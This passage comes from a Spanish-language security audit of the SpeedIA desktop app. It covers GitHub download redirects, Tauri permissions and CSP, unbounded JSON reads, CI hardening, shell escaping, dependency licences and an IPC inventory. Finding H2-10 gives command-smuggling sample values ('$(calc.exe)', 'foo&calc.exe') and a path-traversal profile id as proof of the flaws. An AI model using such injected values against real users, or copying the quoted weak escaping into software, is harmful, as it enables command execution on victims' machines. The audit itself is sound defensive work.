  - Un usuario en Modo Simple hace clic en "Descargar e instalar" con la casilla ya marcada por defecto sin haber visto ningún SHA-256, o elige CUDA y descarga silenciosamente 426 MiB adicionales sin visibilidad del checksum de `cudart`.
  - En CLI, un usuario descarga un asset sin `digest` publicado (como los builds Linux/macOS de los propios tests en `download.rs:1194-1200`) y recibe el mensaje engañoso `"SHA-256 verified: ..."`.
  - Si `ggml-org/llama.cpp` añade un archivo `llama-bNNNNN-bin-win-avx512-x64.zip` o `llama-bNNNNN-bin-win-hip-x64.zip`, SpeedIA lo clasificará erróneamente como `cpu` y lo priorizará alfabéticamente sobre `llama-bNNNNN-bin-win-cpu-x64.zip`.
- **Recomendación concreta:**
  - Configurar `reqwest::redirect::Policy::custom(...)` restringiendo el host de cada redirección a una lista permitida de dominios de GitHub (`api.github.com`, `github.com`, `*.githubusercontent.com` acotado a `objects.githubusercontent.com`, `release-assets.githubusercontent.com`, `github-releases.githubusercontent.com`).
  - Fallar explícitamente si `asset.digest` es `Some(...)` pero no es un SHA-256 válido; añadir `sha256_verified: bool` (y metadatos del companion) a `InstalledEngineEntry`; corregir `speedia-cli` para imprimir `"SHA-256 (unverified — not published by release)"` cuando `option.sha256.is_none()` y mostrar una advertencia explícita en la UI si falta checksum.
  - Cambiar `SimpleModePanel.tsx:121` a `useState(false)` y mostrar en ambos paneles el SHA-256 principal y, si existe, el nombre, tamaño y SHA-256 del `companion_asset`.
  - Endurecer `classify_asset` para exigir el prefijo `llama-` (o `cudart-`) y token `bin`, reconocer variantes explícitas (`hip`, `avx2`, `avx512`, `noavx`, `kompute`) en lugar de caer silenciosamente en `Cpu`, filtrar URLs no-HTTPS al listar y ordenar/comparar releases con criterio explícito.

---

### [H2-07] Capacidades de Tauri más amplias de lo necesario (`core:default`, `dialog:default`) y CSP incompleta (`'unsafe-inline'` sin `base-uri`/`form-action`/`object-src`)

- **Severidad:** Media
- **Archivo y línea:**
  - `src-tauri/capabilities/default.json:1-7`
  - `src-tauri/tauri.conf.json:30-32`
  - `src-tauri/build.rs:1-3`
  - `ui/src/App.tsx:2-4`, `ui/src/components/TunerPanel.tsx:268`
- **Qué ocurre y evidencia:**
  La sección 6 de `CONTEXTO_AUDITORIA_SpeedIA.md` exige *"Permisos mínimos por comando, CSP estricta, sin exponer shell ni acceso libre al sistema de archivos al frontend"*.
  1. **Capacidades sobredimensionadas (`capabilities/default.json:6`):**
     ```json
     "permissions": ["core:default", "dialog:default"]
     ```
     La inspección del frontend confirma que `ui/src/` únicamente importa `invoke` (`@tauri-apps/api/core`), `listen` (`@tauri-apps/api/event`) y `open`/`save` (`@tauri-apps/plugin-dialog`). Sin embargo:
     - `core:default` en `tauri 2.13.0` habilita los sets por defecto de **9 plugins internos**: `core:path`, `core:event`, `core:window`, `core:webview`, `core:app`, `core:image`, `core:resources`, `core:menu` y `core:tray`. Esto permite que el WebView consulte rutas del sistema (`core:path`), emita eventos arbitrarios (`core:event:allow-emit`) o manipule la ventana, el menú y el icono de bandeja (`core:tray`, `core:menu`).
     - `dialog:default` en `tauri-plugin-dialog 2.9.0` habilita `dialog:allow-message`, además de `dialog:allow-open` y `dialog:allow-save`.
     - `src-tauri/build.rs` llama a `tauri_build::build()` sin declarar un manifiesto ACL por comando personalizado (`AppManifest::commands`), por lo que los 35 comandos IPC quedan accesibles en bloque.
  2. **Política CSP incompleta (`tauri.conf.json:31`):**
     ```json
     "csp": "default-src 'self'; img-src 'self' data:; style-src 'self' 'unsafe-inline'"
     ```
     - Incluye `'unsafe-inline'` en `style-src` innecesariamente (en todo `ui/src/` solo existe un único atributo dinámico `style={{ width: `${percent}%` }}` en `TunerPanel.tsx:268`, que React aplica vía CSSOM y puede sustituirse por `<progress>`).
     - Omite directivas que **no heredan** de `default-src`: `base-uri 'none'`, `form-action 'none'` y `frame-ancestors 'none'`, y no declara explícitamente `object-src 'none'`.
  *(Aspectos positivos verificados: `withGlobalTauri` permanece desactivado, `assetProtocol` no está habilitado, no se incluye `tauri-plugin-shell`, y `tauri-plugin-fs` —presente como dependencia transitiva de `tauri-plugin-dialog`— no se registra en `tauri::Builder`.)*
- **Cómo explotarlo o en qué condiciones falla:**
  Como defensa en profundidad, si una vulnerabilidad futura permitiera inyección de HTML/JS en el WebView, `'unsafe-inline'` en estilos y la ausencia de `base-uri 'none'`/`form-action 'none'` amplían la superficie de inyección CSS/UI redressing, mientras que `core:default` concede acceso innecesario a rutas del SO (`core:path`), eventos y bandeja del sistema (`core:tray`, `core:menu`).
- **Recomendación concreta:**
  - Sustituir `"core:default"` y `"dialog:default"` en `src-tauri/capabilities/default.json` por los permisos mínimos efectivos: `core:event:allow-listen`, `core:event:allow-unlisten`, `dialog:allow-open` y `dialog:allow-save` (o mover los diálogos al lado Rust y eliminar incluso los permisos de diálogo en el frontend).
  - Endurecer la CSP en `src-tauri/tauri.conf.json` a:
    `"default-src 'none'; script-src 'self'; style-src 'self'; img-src 'self' data:; font-src 'self'; connect-src 'self' ipc: http://ipc.localhost; object-src 'none'; base-uri 'none'; form-action 'none'; frame-ancestors 'none'"`
    y reemplazar `style={{ width: ... }}` en `TunerPanel.tsx:268` por un elemento nativo `<progress value={percent} max={100}>`.

---

### [H2-08] Validación insuficiente en perfiles y archivos JSON locales: lectura sin límite de tamaño (OOM), `Profile.id`/`name` sin saneo, `bench_cache.json`/`engine.json` sin validar y opciones IPC sin cotas

- **Severidad:** Media
- **Archivo y línea:**
  - `crates/speedia-core/src/profile.rs:65-83` (`Profile::validate`), `110-113` (`import_from_path`), `177-185` (`ProfileStore::load_from_path`), `209-227` (`upsert_custom`), `246-259` (`import_profile`)
  - `crates/speedia-core/src/tuner.rs:893-910` (`BenchCacheStore::validate`, `load_from_path`), `1075-1088` (`TunerCheckpoint::validate`, `load_from_path`)
  - `crates/speedia-engine/src/discovery.rs:89-110` (`load_settings`)
  - `crates/speedia-engine/src/download.rs:561-583` (`load_installed_manifest`)
  - `src-tauri/src/lib.rs:483-495`, `813-818` (`start_engine`), `1057-1101` (`save_custom_profile`), `1511-1514` (`start_autotune`)
  - `ui/src/App.tsx:697`
- **Qué ocurre y evidencia:**
  *(Complementa `H-01` de la pasada 1 sobre `extra_args`/rangos del catálogo y `H-07` sobre `restore.json`; aquí se reporta solo lo nuevo.)*
  1. **Lectura ilimitada de archivos JSON (riesgo de OOM):** `Profile::import_from_path` (`profile.rs:111`), `ProfileStore::load_from_path` (`181`), `BenchCacheStore::load_from_path` (`tuner.rs:906`), `TunerCheckpoint::load_from_path` (`tuner.rs:1084`), `load_settings` (`discovery.rs:94`) y `load_installed_manifest` (`download.rs:568`) invocan `fs::read_to_string(path)` sin comprobar el tamaño del archivo previamente.
  2. **`Profile.id`, `name` y `description` sin límites ni saneo:** `Profile::validate` (`profile.rs:67-76`) solo comprueba `!is_empty()`. En `ProfileStore::import_profile` (`250-254`), si el `id` del JSON importado no colisiona con un perfil predefinido ni existente, se **conserva tal cual** —admitiendo separadores de ruta (`../../foo`), caracteres de control, caracteres inválidos de Windows (`* ? < > | "`) o cadenas de megabytes— y lo mismo ocurre con `id` en `save_custom_profile` (`lib.rs:1073`, `profile.rs:211`). Luego `App.tsx:697` usa `profileId.replace(/[:/\\]/g, "-")` como `defaultPath` de exportación (sin eliminar `..`, caracteres inválidos de Windows ni nombres reservados), y `tray.rs:265, 351` inserta `entry.id` y `entry.name` directamente en menús nativos del SO.
  3. **Deserialización sin validación semántica en `bench_cache.json`, `tuner_checkpoint.json` y `engine.json`:** `BenchCacheStore::validate` (`tuner.rs:893-899`) y `TunerCheckpoint::validate` (`1075-1077`) únicamente comprueban el string `schema`, sin validar los `Profile`/`EngineConfig` internos, a pesar de que `resolve_profile_launch_config` (`src-tauri/src/lib.rs:483-495`) toma directamente `tuned.profile.config` de `bench_cache.json` para lanzar `llama-server`. Igualmente, `load_settings` (`discovery.rs:100-109`) solo comprueba `schema` y no valida `settings.host` (loopback) ni `settings.port != 0`.
  4. **Parámetros IPC sin cota superior:** `start_autotune` (`lib.rs:1511-1514`) aplica `.max(5)` a `time_budget_secs` sin tope máximo (p. ej. `u64::MAX`), y `start_engine` (`lib.rs:818`) acepta `LifecycleOptions` arbitrarios (`max_restart_attempts = u32::MAX`, `backoff_ms`, `startup_timeout_secs`, `idle_timeout_secs = Some(0)`).
- **Cómo explotarlo o en qué condiciones falla:**
  - Seleccionar accidentalmente un archivo `.gguf` de varios GiB en "Importar perfil JSON" (o un JSON malicioso) intenta cargarlo entero en RAM, provocando fallo por falta de memoria.
  - Un perfil JSON compartido con `"id": "....\\..\\CON"`, `"name"` de 100 KB o con caracteres de control se importa sin rechazo, degrada el menú de bandeja y produce nombres de archivo inválidos en el diálogo de exportación.
  - Un `bench_cache.json` o `engine.json` alterado (por ejemplo vía `H2-02` o `H2-05`) inyecta configuraciones no validadas directamente en `launch_with_profile`.
- **Recomendación concreta:**
  - Crear un helper `read_json_file_bounded(path, max_bytes)` (p. ej. 256 KiB para perfiles/settings/manifiesto y 8 MiB para `bench_cache.json`) que use `File::open` + `Read::take(max_bytes + 1)` antes de deserializar.
  - En `Profile::validate`, imponer longitudes máximas (p. ej. `id <= 80`, `name <= 100`, `description <= 500`), restringir `id` a `[a-zA-Z0-9:_-]+` (o generar siempre un ID seguro `custom:<slug>` al importar en `import_profile` y `upsert_custom`), y rechazar caracteres de control en `name`/`description`.
  - Validar todos los `Profile`/`EngineConfig` en `BenchCacheStore::validate`/`TunerCheckpoint::validate` y validar `host` loopback + `port > 0` en `load_settings`. Acotar `time_budget_secs` (p. ej. `5..=3600`) y `LifecycleOptions` (`max_restart_attempts <= 20`, `backoff_ms <= 60_000`, `startup_timeout_secs: 5..=600`).

---

### [H2-09] Endurecimiento pendiente en GitHub Actions y empaquetado: acciones sin fijar por SHA, `ci.yml` sin `permissions`, ausencia de auditoría automática y riesgos en `package-windows.ps1`

- **Severidad:** Media
- **Archivo y línea:**
  - `.github/workflows/ci.yml:1-98` (especialmente `19, 20, 33, 34, 56, 70, 80, 84`)
  - `.github/workflows/release.yml:1-96` (especialmente `22, 24, 38, 42, 91-96`)
  - `scripts/package-windows.ps1:71`, `106-122`
- **Qué ocurre y evidencia:**
  1. **Acciones externas sin fijar a SHA de commit inmutable:** Tanto `ci.yml` como `release.yml` referencian acciones mediante etiquetas móviles o ramas:
     - `actions/checkout@v7`
     - `actions/setup-node@v7`
     - `dtolnay/rust-toolchain@stable` (rama móvil, ni siquiera versión fija)
     - `Swatinem/rust-cache@v2` (acción de terceros con tag mayor móvil, ejecutándose también dentro del job de release con `contents: write`)
  2. **Sin bloque `permissions` en `.github/workflows/ci.yml`:** El workflow no declara `permissions: contents: read`. Si la configuración por defecto del repositorio/organización concede lectura y escritura a `GITHUB_TOKEN`, todos los jobs de CI (incluidos PRs de ramas internas) heredan permisos de escritura innecesarios.
  3. **Sin grupo `concurrency` ni comprobación de `$LASTEXITCODE` en `.github/workflows/release.yml`:** Dos ejecuciones simultáneas sobre el mismo tag pueden competir en `gh release upload --clobber`, produciendo desajuste entre los instaladores y `SHA256SUMS.txt`. Además, en `release.yml:91-96`, las invocaciones a `gh release edit`, `gh release upload` y `gh release create` no comprueban `$LASTEXITCODE` (en PowerShell, `$ErrorActionPreference = "Stop"` no detiene la ejecución ante códigos de salida distintos de cero de comandos nativos salvo activar `$PSNativeCommandUseErrorActionPreference = $true`).
  4. **Sin comprobaciones de seguridad de dependencias en CI:** Ni `ci.yml` ni `release.yml` ejecutan `npm audit`, `cargo audit` ni `cargo deny check`.
  5. **Empaquetado no determinista/tolerante a fallos en `scripts/package-windows.ps1`:** La línea `71` no vacía `$ReleaseDir` antes de copiar artefactos, por lo que artefactos antiguos presentes en `dist\release` se incluyen en `SHA256SUMS.txt` (`122`) y en la subida (`release.yml:82`). Asimismo, las líneas `107-119` usan `Select-Object -First 1` sin verificar versión y omiten en silencio el instalador NSIS o MSI si alguno no se generó.
  *(Sobre manejo de secretos: se verificó que los workflows no definen secretos personalizados ni credenciales embebidas; solo pasan `GH_TOKEN: ${{ github.token }}` en `release.yml:57`.)*
- **Cómo explotarlo o en qué condiciones falla:**
  - Un compromiso de la cuenta o del tag móvil `Swatinem/rust-cache@v2` o `dtolnay/rust-toolchain@stable` ejecutaría código arbitrario en los runners de CI y en el runner de publicación de releases (con capacidad de manipular artefactos antes de generar `SHA256SUMS.txt`).
  - Al ejecutar `package-windows.ps1` localmente para dos versiones consecutivas (p. ej. `0.1.0` y `0.2.0`), `dist\release` mezcla ambos conjuntos de binarios y `SHA256SUMS.txt` firma archivos obsoletos.
- **Recomendación concreta:**
  - Fijar todas las acciones en `ci.yml` y `release.yml` a su SHA completo de 40 caracteres (con comentario de versión) y habilitar Dependabot para `github-actions`, `cargo` y `npm`.
  - Añadir `permissions: contents: read` en la raíz de `ci.yml` y `persist-credentials: false` en todos los `actions/checkout`.
  - Añadir `concurrency` en `release.yml`, fijar `$PSNativeCommandUseErrorActionPreference = $true` (y verificar `$LASTEXITCODE`), y añadir jobs de `npm audit --audit-level=moderate`, `cargo audit` y `cargo deny check` en `ci.yml`.
  - En `scripts/package-windows.ps1`, limpiar `$ReleaseDir` al inicio del empaquetado y fallar con `throw` si falta el instalador NSIS o MSI cuando se solicita en `$Bundles`.

---

### [H2-10] Escapado incompleto para shell en `format_command_line` (comando copiable en la UI) y ausencia de saneo visual (BiDi/ANSI/control) en vistas críticas

- **Severidad:** Baja
- **Archivo y línea:**
  - `crates/speedia-core/src/engine_config.rs:495-511` (`format_command_line`)
  - `ui/src/components/SimpleModePanel.tsx:627-634`, `689-694`
  - `ui/src/components/AdvancedParamsPanel.tsx:139-148`, `562-564`
  - `ui/src/components/EnginePanel.tsx:444-449`
- **Qué ocurre y evidencia:**
  *(Nota: la ejecución directa de `llama-server` usa vectores de argumentos sin shell —Invariante 7— y no se ve afectada aquí.)*
  La función `format_command_line` construye el comando que la interfaz muestra y copia al portapapeles (`SimpleModePanel.tsx:627`, `AdvancedParamsPanel.tsx:142`):
  ```rust
  // crates/speedia-core/src/engine_config.rs:495-511
  pub fn format_command_line(args: &[String]) -> String {
      args.iter()
          .map(|arg| {
              if arg.is_empty()
                  || arg
                      .chars()
                      .any(|c| c.is_whitespace() || matches!(c, '"' | '\'' | '\\'))
              {
                  let escaped = arg.replace('"', "\\\"");
                  format!("\"{escaped}\"")
              } else {
                  arg.clone()
              }
          })
          .collect::<Vec<_>>()
          .join(" ")
  }
  ```
  - No entrecomilla ni escapa metacaracteres de PowerShell, `cmd.exe` o POSIX (`;`, `&`, `|`, `$`, `` ` ``, `(`, `)`, `>`, `<`, `%`, `^`, `!`, `\n`). Además, en PowerShell y bash, las comillas dobles `"..."` siguen expandiendo `$(...)`, `` `...` `` y `$VAR`, y en `cmd.exe` expanden `%VAR%`.
  - Adicionalmente, en el frontend no se eliminan caracteres de control, secuencias ANSI ni caracteres Unicode bidireccionales (`U+202E` RLO, etc.) al renderizar el comando generado, los logs o nombres de modelos/perfiles.
- **Cómo explotarlo o en qué condiciones falla:**
  Un perfil JSON importado con `"override_tensors": ["$(calc.exe)"]` o `"foo&calc.exe"` (o un archivo `.gguf` con metacaracteres en el nombre) produce un comando copiable que, si el usuario pulsa "Copiar" y lo pega en PowerShell o `cmd.exe` para depurar o automatizar, ejecuta el comando inyectado. Asimismo, caracteres BiDi o saltos de línea incrustados en `override_tensors` o en rutas pueden ofuscar visualmente los argumentos mostrados en la caja de transparencia del comando.
- **Recomendación concreta:**
  - En `format_command_line`, usar comillas simples (`'...'`, escapando `'` como `''` en PowerShell o `'\''` en POSIX) siempre que un argumento contenga cualquier carácter fuera del conjunto seguro `[A-Za-z0-9._:/\\=-]` (y evitar caracteres de control/saltos de línea en `EngineConfig::validate_parameters`, especialmente en `override_tensors`).
  - Filtrar caracteres de control no imprimibles (salvo `\t`) y caracteres Unicode BiDi en el visor de comando, nombres de perfiles/modelos y visor de logs (o sustituir secuencias ANSI en logs).

---

### [H2-11] Dependencias y licencias: `tar 0.4.46` con CVE conocido (no alcanzable), 5 crates `MPL-2.0` en runtime sin avisos de terceros y `rustls::crypto::ring` deprecado

- **Severidad:** Baja
- **Archivo y línea:**
  - `Cargo.toml:22, 27`, `Cargo.lock` (`tar 0.4.46`, `option-ext 0.2.0`, `cssparser 0.38.0`, `cssparser-macros 0.7.1`, `dtoa-short 0.3.5`, `selectors 0.41.0`, `ring 0.17.14`, `tao 0.38.0`, `zopfli 0.8.4`, `rustls 0.23.48`, `gtk`/`gdk`/`atk` `0.19.0`)
  - `crates/speedia-engine/src/download.rs:33-34`
  - `scripts/package-windows.ps1:76`, `src-tauri/tauri.conf.json:40`
  - `ui/package.json`, `ui/package-lock.json`
- **Qué ocurre y evidencia:**
  - **Ejecución de herramientas:**
    - `npm audit` en `ui/`: ejecutado con éxito (`exit 0`), **0 vulnerabilidades** en 107 paquetes (12 prod, 76 dev, 60 optional).
    - `cargo audit` y `cargo deny`: **no están instalados en el entorno**; se realizó auditoría manual completa mediante `cargo metadata --locked --format-version 1`, `cargo tree`, inspección de `Cargo.lock` y `ui/package-lock.json`, y contraste contra avisos RustSec/CVE.
  - **Vulnerabilidades y mantenimiento:**
    1. **`tar 0.4.46` (`CVE-2026-70622`):** Afecta a `tar` `0.4.11`–`0.4.46` en `Builder::append_dir_all()` (escape de symlinks al crear archivos tar; parcheado en `>= 0.4.47`). En SpeedIA **no es explotable actualmente** porque solo se usa `tar::Archive` para lectura/extracción (`download.rs:15, 957`), pero conviene actualizar la versión fijada en `Cargo.lock`.
    2. **Crates críticos ya parcheados en `Cargo.lock`:** `zip 9.9.0` (`>= 9.0.5`, cubre `RUSTSEC-2026-0548`), `rustls-webpki 0.103.17` (`>= 0.103.16`, cubre `RUSTSEC-2026-0382`), `ring 0.17.14` (`>= 0.17.12`, cubre `RUSTSEC-2025-0009`), `bytes 1.12.2`, `time 0.3.55`, `h2 0.4.21` y `tracing-subscriber 0.3.23`.
    3. **Proveedor criptográfico deprecado:** `rustls 0.23.48` deprecó `rustls::crypto::ring` (sin soporte PQC; `aws-lc-rs` es el proveedor predeterminado actual) y `download.rs:33` suprime el aviso con `#[allow(deprecated)]`.
    4. **Dependencias GTK3 en Linux (compiladas en CI):** Tauri 2 arrastra `gtk`/`gdk`/`atk`/`gdkx11` `0.19.0` (rama GTK3 históricamente marcada sin mantenimiento en RustSec).
    5. **Duplicación menor de crates:** 12 crates duplicados en Windows (`getrandom` 0.2/0.3/0.4, `schemars` 0.8/0.9/1.2, `syn` 2/3, `jiff` 0.2/1.1, `windows-sys` 0.61/0.101, etc.).
  - **Compatibilidad de licencias con MIT (311 crates externos en runtime Windows x64; 493 todas las plataformas; 107 paquetes npm):**
    - **Ninguna licencia copyleft fuerte (GPL/AGPL)** en todo el árbol (`r-efi` en no-Windows es `MIT OR Apache-2.0 OR LGPL-2.1-or-later`, utilizable bajo MIT).
    - **5 crates `MPL-2.0` enlazados en runtime Windows x64:** `option-ext 0.2.0` (vía `directories 6.0.0` y `tauri -> dirs`), más `cssparser 0.38.0`, `cssparser-macros 0.7.1`, `dtoa-short 0.3.5` y `selectors 0.41.0` (vía `tauri-utils -> dom_query`). En `ui/`, `lightningcss 1.33.0` (`MPL-2.0`, 12 entradas con binarios de plataforma) es únicamente `devDependency` de compilación (Vite 8) y no se empaqueta en `ui/dist`.
    - `MPL-2.0` **es compatible** con licenciar SpeedIA bajo `MIT` (MPL-2.0 §3.3), pero exige que al distribuir ejecutables compilados se informe a los usuarios dónde obtener el código fuente de los componentes MPL-2.0 y se incluya su texto de licencia. Asimismo, las dependencias `Apache-2.0` (`tao`, `zopfli`, `ring`, `sync_wrapper`), `ISC` (`ring`, `rustls-webpki`, `untrusted`), `BSD-3-Clause`, `Unicode-3.0` y `MIT` requieren incluir los avisos de licencia/copyright en la distribución binaria. Actualmente `scripts/package-windows.ps1:76` y `tauri.conf.json:40` solo empaquetan el `LICENSE` de SpeedIA.
- **Cómo explotarlo o en qué condiciones falla:**
  Distribuir los paquetes de release (`portable.zip`, `setup.exe`, `.msi`) sin avisos de terceros incumple formalmente los requisitos de atribución/aviso de `MPL-2.0`, `Apache-2.0`, `ISC`, `BSD-3-Clause` y `MIT`. La falta de `cargo audit`/`cargo deny` en CI impide detectar automáticamente futuras vulnerabilidades o regresiones de licencia.
- **Recomendación concreta:**
  - Actualizar `tar` a `>= 0.4.47` (`cargo update -p tar`).
  - Añadir `deny.toml` y generar un archivo `THIRD_PARTY_LICENSES.txt` (p. ej. con `cargo-about` o `cargo-license`) incluido en `scripts/package-windows.ps1` y en `bundle.resources` de `tauri.conf.json`, reflejando los componentes `MPL-2.0` (con enlace al repositorio fuente), `Apache-2.0`, `ISC`, `BSD-3-Clause`, `Unicode-3.0` y `MIT`.
  - Planificar la migración de `rustls::crypto::ring` a `aws-lc-rs` (o seguimiento de la transición de `rustls 0.24`) y añadir `cargo audit`, `cargo deny check` y `npm audit` a `.github/workflows/ci.yml`.

---

### [H2-12] Postura XSS limpia en el frontend (`ui/`) y observaciones menores de atomicidad y concurrencia en escritura de archivos

- **Severidad:** Informativa
- **Archivo y línea:**
  - `ui/src/**/*.tsx`, `ui/src/i18n/index.ts:26-28`
  - `crates/speedia-core/src/profile.rs:376-384`, `crates/speedia-core/src/tuner.rs:2535-2543`
  - `crates/speedia-engine/src/discovery.rs:118`, `crates/speedia-engine/src/download.rs:636-650`
- **Qué ocurre y evidencia:**
  1. **Auditoría XSS del frontend (`ui/`):** Se inspeccionaron todos los componentes (`App.tsx`, `SimpleModePanel.tsx`, `AdvancedParamsPanel.tsx`, `EnginePanel.tsx`, `SystemSafetyPanel.tsx`, `TunerPanel.tsx`), utilidades (`format.ts`, `profiles.ts`, `tuner.ts`), `index.html` y `i18n/index.ts`. **No se encontró ningún sumidero XSS**: cero usos de `dangerouslySetInnerHTML`, `innerHTML`, `outerHTML`, `document.write`, `eval`, `new Function`, `<Trans>`, `window.open`, enlaces `href` dinámicos, `fetch`/`WebSocket`/`XMLHttpRequest` ni `localStorage`. Todos los datos no confiables (logs de `llama-server`, nombres/metadatos GGUF, nombres/descripciones de perfiles, tags/assets/SHA-256 de GitHub, nombres de GPU/CPU y planes de energía) se renderizan como nodos de texto JSX escapados por React. La opción `interpolation.escapeValue: false` en `i18n/index.ts:27` es segura en el estado actual porque la salida de `t()` solo se inserta como texto React.
  2. **Escrituras no atómicas o con `.tmp` fijo (extensión de `H-02` y `H-03`):**
     - `save_settings` (`discovery.rs:118`) usa `std::fs::write` directo (no atómico), con riesgo de truncar `engine.json` ante cierre abrupto.
     - `write_atomic` en `profile.rs:376-384` y `tuner.rs:2535-2543` usa el sufijo fijo `<archivo>.tmp` (igual que `restore.rs:197` señalado en `H-03`), vulnerable a colisiones entre procesos concurrentes y dejando `.tmp` huérfano si `fs::rename` falla.
     - En `download.rs:636-650`, dos descargas concurrentes del mismo asset dentro del mismo segundo colisionan en `staging_dir` (`extract_{safe_dir_name}_{now_unix_secs()}`) y en `<cache_dir>/<asset_name>.part`.
- **Cómo explotarlo o en qué condiciones falla:**
  Si se invoca `download_llama_release` dos veces en paralelo o se escribe `profiles.json`/`engine.json` desde CLI y GUI a la vez, pueden producirse errores `ERROR_SHARING_VIOLATION` o archivos truncados.
- **Recomendación concreta:**
  - Unificar todas las escrituras de configuración (`engine.json`, `installed_engines.json`, `profiles.json`, `bench_cache.json`, `tuner_checkpoint.json`) en una única rutina de escritura atómica con sufijo único (`<pid>.<nonce>.tmp`) y limpieza del temporal en error, y serializar descargas de motor mediante un mutex/lock en `AppEngineState`.
  - Mantener la prohibición de `dangerouslySetInnerHTML` y `<Trans>` con contenido no confiable en futuras etapas (especialmente Etapa 6/7).

---

## 3. Resumen de inventario de superficie auditada

### 3.1 Comandos IPC de Tauri (35 comandos en `src-tauri/src/lib.rs:1788-1824`)

| Categoría | Comandos | Validación de entrada / Observación |
| --- | --- | --- |
| Información y catálogo | `get_app_info`, `get_param_catalog`, `set_ui_language` | Sin riesgo de entrada (`lang` se normaliza a `En`/`Es`). |
| Hardware y planificación | `detect_hardware`, `plan_model` | `plan_model` abre cualquier ruta local o UNC (`H2-02`). |
| Descubrimiento y descarga | `list_engines`, `set_custom_engine_path`, `fetch_llama_releases`, `download_llama_release`, `accept_managed_engine`, `probe_engine` | **`download_llama_release` (Crítica `H2-01`)** acepta URL/path/hash/size/accepted arbitrarios; `set_custom_engine_path` y `probe_engine` aceptan cualquier ejecutable o UNC (`H2-02`). |
| Ciclo de vida del motor | `preview_engine_command`, `start_engine`, `stop_engine`, `restart_engine`, `get_engine_status`, `get_engine_logs`, `clear_engine_logs` | `binary_path` sin validar (`H2-02`), `start_engine` persiste `host` antes de validar (`H2-02`), `LifecycleOptions` sin cotas (`H2-08`), `extra_args` (`H-01`), carreras (`H-04`). |
| Seguridad del sistema | `get_system_safety_status`, `update_system_safety_settings`, `run_startup_recovery`, `dismiss_recovery_notice`, `clear_dry_run_log` | `ProcessPriority` tipado (`H-09` en pasada 1 para `dry_run` en caliente). |
| Perfiles | `list_profiles`, `set_active_profile`, `save_custom_profile`, `delete_custom_profile`, `export_profile_json`, `import_profile_json`, `launch_with_profile` | **`export_profile_json` escribe en cualquier ruta (`H2-02`)**; `import_profile_json` sin límite de tamaño ni saneo de `id` (`H2-08`); `binary_path`/`model_path` admiten UNC (`H2-02`). |
| Autoajuste | `get_tuner_status`, `start_autotune`, `cancel_autotune`, `clear_tuner_checkpoint`, `clear_bench_cache` | `time_budget_secs` sin tope máximo (`H2-08`), `binary_path`/`model_path` admiten UNC (`H2-02`). |

### 3.2 Resumen de dependencias y licencias

| Ecosistema | Total inspeccionado | Vulnerabilidades detectadas | Licencias relevantes | Compatibilidad con MIT |
| --- | --- | --- | --- | --- |
| Rust (runtime Windows x64) | 311 crates externos (`cargo metadata --locked`) | `tar 0.4.46` (`CVE-2026-70622`, no alcanzable en uso actual); `rustls::crypto::ring` deprecado; `cargo-audit`/`cargo-deny` no instalados | 5 crates `MPL-2.0` (`option-ext`, `cssparser`, `cssparser-macros`, `dtoa-short`, `selectors`), `Apache-2.0`, `ISC`, `BSD-3-Clause`, `Unicode-3.0`, `Zlib`, `MIT` | **Compatible**, pero faltan avisos `THIRD_PARTY_LICENSES` en los artefactos distribuidos (`H2-11`). |
| Rust (todas las plataformas) | 493 crates externos | Bindings GTK3 Linux (`gtk`/`gdk`/`atk` `0.19.0`) en mantenimiento limitado | Igual que Windows + `CDLA-Permissive-2.0` (`webpki-root-certs`) y `r-efi` (`MIT OR Apache-2.0 OR LGPL-2.1-or-later`, elegible bajo MIT) | **Compatible** (sin GPL/AGPL). |
| npm (`ui/`) | 107 paquetes (`package-lock.json`) | **0 vulnerabilidades** (`npm audit` ejecutado) | `MIT` (56), `Apache-2.0` (23), `Apache-2.0 OR MIT` (14), `MPL-2.0` (12 — solo `lightningcss` en `devDependencies`), `ISC` (1), `BSD-3-Clause` (1) | **Compatible** (los paquetes `MPL-2.0` no se empaquetan en `ui/dist`). |

---

## 4. Evaluación de invariantes aplicables (Sección 7 — Invariantes 4, 5, 6, 7 y 8)

| # | Invariante | Estado (Pasada 2) | Justificación y evidencia |
| --- | --- | --- | --- |
| 4 | **Solo local** (`llama-server` y panel web solo en `127.0.0.1`) | **Se incumple** | El panel web aún no está implementado (Etapa 7). Al bypass vía `extra_args` y la aceptación de `localhost`/`::1` de la pasada 1 (`H-01`), se suma que `start_engine_blocking` (`src-tauri/src/lib.rs:782-794`) guarda `config.host` en `engine.json` antes de validarlo y `load_settings` (`discovery.rs:89-110`) no valida loopback (`H2-02`, `H2-08`), además de la ejecución de binarios arbitrarios vía `download_llama_release` / `binary_path` (`H2-01`, `H2-02`). *(Positivo: Vite dev server y `devUrl` sí usan `127.0.0.1:1420`.)* |
| 5 | **Sin telemetría** (sin red salvo descargas iniciadas por el usuario) | **Se incumple** | No existe telemetría propia en Rust ni llamadas de red directas en `ui/src/`. Sin embargo, la restricción de red controlada se incumple porque: (1) `download_llama_release` permite peticiones HTTPS a URLs arbitrarias vía IPC (`H2-01`); (2) `build_https_client` sigue redirecciones hacia cualquier dominio HTTPS sin lista permitida (`H2-06`); (3) las rutas UNC en comandos IPC disparan tráfico SMB/WebDAV saliente en Windows (`H2-02`); y (4) las descargas CUDA descargan automáticamente un companion `cudart-*` (~426 MiB) no mostrado al usuario en la UI (`H2-06`). *(Complementa `H-01` sobre `--hf-repo`/`--model-url`.)* |
| 6 | **Sin ejecución no confirmada** (binario descargado requiere aceptación explícita) | **Se incumple** | Además de lo reportado en `H-02` (ejecución automática en GUI/CLI y verificación *fail-open*), la pasada 2 encuentra que: (1) en Modo Simple `acceptDownload` viene pre-marcado en `true` y no muestra el SHA-256 (`SimpleModePanel.tsx:121`, `H2-06`); (2) el comando IPC `download_llama_release` acepta `accepted_by_user: true` y la URL directamente desde JS (`H2-01`); (3) `binary_path` permite ejecutar archivos locales o UNC sin pasar por aceptación (`H2-02`); y (4) el fallback `%TEMP%\speedia` (`/tmp/speedia`) permite plantar manifiestos/ajustes pre-aceptados (`H2-05`). |
| 7 | **Argumentos seguros** (ningún comando se construye concatenando texto para un shell) | **Se cumple en el núcleo; se incumple en el workflow de release y parcialmente en el comando copiable** | En el núcleo Rust de la app no se construyen comandos para shell (verificado en pasada 1 y sin nuevas invocaciones en pasada 2). No obstante, `format_command_line()` (`engine_config.rs:495-511`) genera la línea de comando copiable de la UI sin escapar metacaracteres de shell (`$`, `` ` ``, `&`, `|`, `;`, `%`), arriesgando ejecución al copiar/pegar (`H2-10`), y `.github/workflows/release.yml:50, 60` concatena `${{ inputs.tag }}` y `${{ github.ref_name }}` directamente en un script PowerShell (`H2-03`). |
